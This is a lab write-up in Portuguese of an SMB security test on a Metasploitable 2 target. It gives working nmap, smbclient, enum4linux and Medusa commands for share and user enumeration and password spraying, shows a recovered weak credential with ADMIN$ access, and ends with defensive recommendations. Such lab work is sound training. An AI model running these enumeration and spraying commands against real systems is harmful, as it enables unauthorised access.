
# Teste de Segurança SMB — Enumeração e Password Spraying

## 1. Objetivo

Identificar informações expostas pelo serviço SMB e demonstrar, em um laboratório controlado, os riscos de senhas fracas e reutilizadas.

## 2. Ambiente

- Sistema de origem: Kali Linux
- Sistema de destino: Metasploitable 2
- IP do destino: `192.168.56.101`
- Serviço: SMB (Samba)
- Ferramentas: Nmap, smbclient, enum4linux e Medusa 2.3

## 3. Reconhecimento do serviço

Comando utilizado:

```bash
nmap -p 139,445 -sV 192.168.56.101
```

Foram identificadas as portas TCP 139 e 445 abertas, executando o serviço Samba.

## 4. Enumeração de compartilhamentos

Comando utilizado:

```bash
smbclient -L //192.168.56.101 -N
```

O servidor aceitou uma sessão anônima e revelou os seguintes compartilhamentos:

- print$
- tmp
- opt
- IPC$
- ADMIN$

## 5. Enumeração de usuários

Comando utilizado:

```bash
enum4linux -U 192.168.56.101
```

A ferramenta conseguiu enumerar contas do sistema sem fornecer credenciais. Entre os nomes identificados estavam `msfadmin`, `user`, `root` e `www-data`.

## 6. Password Spraying com Medusa

Foi preparada uma lista com três usuários:

```text
msfadmin
user
www-data
```

Foi utilizada uma única senha de teste: `msfadmin`.

Comando executado:

```bash
medusa -h 192.168.56.101 -U smb-users.txt -p msfadmin -M smbnt -m GROUP:LOCAL
```

### Resultado

O Medusa encontrou uma credencial válida:

```text
User: msfadmin
Password: msfadmin
SUCCESS (ADMIN$ - Access Allowed)
```

O resultado demonstra que a conta `msfadmin` possuía uma senha fraca e que a autenticação concedeu acesso ao compartilhamento administrativo `ADMIN$`.

## 7. Evidências

As capturas de tela estão disponíveis na pasta `images/`:

- `smb-enumeracao.png` — enumeração de compartilhamentos.
- `smb-enumeracao-usuarios.png` — enumeração de usuários.
- `smb-password-spraying.png` — resultado do teste com Medusa.

## 8. Recomendações de segurança

- Utilizar senhas fortes e exclusivas.
- Evitar contas com senhas iguais ao nome do usuário.
- Desabilitar autenticação SMB anônima quando não necessária.
- Restringir o acesso às portas 139 e 445.
- Aplicar o princípio do menor privilégio.
- Monitorar tentativas de autenticação malsucedidas.
- Desabilitar protocolos SMB antigos quando possível.

## 9. Conclusão

O laboratório demonstrou como a enumeração SMB pode revelar informações sobre usuários e compartilhamentos, e como o password spraying pode identificar credenciais fracas.

O teste foi realizado exclusivamente no ambiente virtual autorizado, utilizando o Kali Linux e o Metasploitable 2.
